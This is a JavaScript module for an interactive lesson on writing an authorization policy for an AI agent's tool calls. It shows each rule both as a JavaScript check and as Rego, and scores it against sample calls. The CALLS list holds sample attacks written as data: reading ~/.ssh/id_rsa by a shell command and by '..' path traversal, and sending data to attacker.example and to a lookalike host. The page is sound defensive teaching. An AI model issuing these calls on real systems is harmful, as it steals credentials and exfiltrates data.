import { $, h, fill } from './dom.js';
import { note } from './notes.js';

/* Every rule is written twice: as the check this page runs and as the Rego it shows.
   com/test/rego.test.mjs runs all 128 combinations through both and compares the answers. */
export const RULES = [
  { id: 'tools', name: 'Only approved tools', why: 'Four named tools. Running shell commands isn’t one.',
    deny: c => !['list_processes', 'read_file', 'write_file', 'http_get'].includes(c.tool),
    rego: 'deny contains "tool not approved" if not input.tool in {\n    "list_processes", "read_file", "write_file", "http_get",\n}' },
  { id: 'prefix', name: 'Paths must start with /srv/app/', why: 'Keeps file access in the app’s own folder.',
    deny: c => c.path != null && !c.path.startsWith('/srv/app/'),
    rego: 'deny contains "outside /srv/app" if {\n    input.path\n    not startswith(input.path, "/srv/app/")\n}' },
  { id: 'dots', name: 'No .. in paths', why: 'Two dots mean “go up a folder”.',
    deny: c => !!c.path?.includes('..'),
    rego: 'deny contains "path climbs out" if contains(input.path, "..")' },
  { id: 'hostpre', name: 'Host must start with status.example.com', why: 'The one site this agent needs.',
    deny: c => c.host != null && !c.host.startsWith('status.example.com'),
    rego: 'deny contains "unknown host" if {\n    input.host\n    not startswith(input.host, "status.example.com")\n}' },
  { id: 'host', name: 'Host must be exactly status.example.com', why: 'The same site, compared in full.',
    deny: c => c.host != null && c.host !== 'status.example.com',
    rego: 'deny contains "host not on the list" if input.host != "status.example.com"' },
  { id: 'word', name: 'Block anything that mentions “key”', why: 'Keys are what the attacker wants.',
    deny: c => JSON.stringify(c).includes('key'),
    rego: 'deny contains "mentions a key" if contains(json.marshal(input), "key")' },
  { id: 'write', name: 'Block all writes', why: 'An agent that can’t write can’t do damage.',
    deny: c => c.tool === 'write_file',
    rego: 'deny contains "writes are off" if input.tool == "write_file"' },
];
export const CALLS = [
  { work: true, say: 'See what’s running', in: { tool: 'list_processes' } },
  { work: true, say: 'Read the app’s settings', in: { tool: 'read_file', path: '/srv/app/config.yaml' } },
  { work: true, say: 'Read the keyboard shortcuts', in: { tool: 'read_file', path: '/srv/app/keyboard.json' } },
  { work: true, say: 'Check the status page', in: { tool: 'http_get', host: 'status.example.com', url: '/health' } },
  { work: true, say: 'Save today’s report', in: { tool: 'write_file', path: '/srv/app/reports/today.md' } },
  { say: 'Run a command that prints the key', in: { tool: 'run_command', cmd: 'cat ~/.ssh/id_rsa' } },
  { say: 'Read the key file directly', in: { tool: 'read_file', path: '/home/ops/.ssh/id_rsa' } },
  { say: 'Read it by a scenic route', in: { tool: 'read_file', path: '/srv/app/../../home/ops/.ssh/id_rsa' } },
  { say: 'Send data to a stranger', in: { tool: 'http_get', host: 'attacker.example', url: '/?data=…' } },
  { say: 'Send it to a lookalike', in: { tool: 'http_get', host: 'status.example.com.attacker.example', url: '/health' } },
];
/** The first rule that denies the call, or undefined when it's allowed. */
export const decide = (call, on) => RULES.find(r => on.has(r.id) && r.deny(call));
export const toRego = on => ['package agent.authz', 'import rego.v1', 'default allow := false', 'allow if count(deny) == 0',
  ...(on.size ? RULES.filter(r => on.has(r.id)).map(r => r.rego) : ['deny := set()'])].join('\n\n') + '\n';
const needless = id => ['hostpre', 'word', 'write'].includes(id);

const text = c => `${c.tool}(${c.path ?? c.cmd ?? (c.host ? c.host + c.url : '')})`;

export default function start() {
  const on = new Set(['tools']);
  const rows = CALLS.map(c => h('li', null, h('span', { class: 'say' }, c.say), h('code', null, text(c.in)), h('span', { class: 'res' })));
  fill($('goodCalls'), rows.filter((_, i) => CALLS[i].work)); fill($('badCalls'), rows.filter((_, i) => !CALLS[i].work));
  fill($('rules'), RULES.map(r => h('label', null,
    h('input', { type: 'checkbox', id: `rule-${r.id}`, checked: on.has(r.id), onchange(e) { on[e.target.checked ? 'add' : 'delete'](r.id); update(true); } }),
    h('span', null, h('b', null, r.name), h('span', null, r.why)))));

  function update(touched) {
    let worked = 0, stopped = 0;
    CALLS.forEach((c, i) => {
      const rule = decide(c.in, on), good = c.work ? !rule : !!rule;
      if (c.work && !rule) worked++; if (!c.work && rule) stopped++;
      rows[i].className = good ? 'ok' : 'no';
      rows[i].lastChild.textContent = c.work ? (rule ? 'Blocked by mistake' : 'Done') : (rule ? 'Stopped' : 'Got through');
    });
    $('workScore').textContent = `${worked} of 5 done`; $('attackScore').textContent = `${stopped} of 5 stopped`;
    $('regoOut').textContent = toRego(on);
    const v = $('policyVerdict'), extra = RULES.filter(r => on.has(r.id) && needless(r.id));
    v.className = 'verdict';
    if (worked === 5 && stopped === 5) {
      v.classList.add('good');
      v.textContent = extra.length ? 'All five attacks stopped, all five jobs done. One rule here does nothing the others don’t. Can you find it?' : 'Four rules, nothing wasted. Every attack stopped and every job done.';
      if (touched) note('policy', `Wrote a ${on.size}-rule policy that stopped every attack and broke nothing.`);
    } else if (worked < 5 && on.has('word')) { v.textContent = 'Blocking the word “key” broke the keyboard file, and the attacks never said “key” at all.'; v.classList.add('bad'); }
    else if (worked < 5) { v.textContent = 'That stopped the agent from doing its job, and no attack here needed a write.'; v.classList.add('bad'); }
    else if (stopped === 0) v.textContent = 'Everything gets through. Switch some rules on.';
    else v.textContent = `${5 - stopped} still ${5 - stopped === 1 ? 'gets' : 'get'} through. Read exactly what ${5 - stopped === 1 ? 'it asks' : 'they ask'} for.`;
  }
  $('policyReset').onclick = () => { on.clear(); for (const r of RULES) $(`rule-${r.id}`).checked = false; update(true); };
  $('regoBox').open = innerWidth > 860;
  update();
}
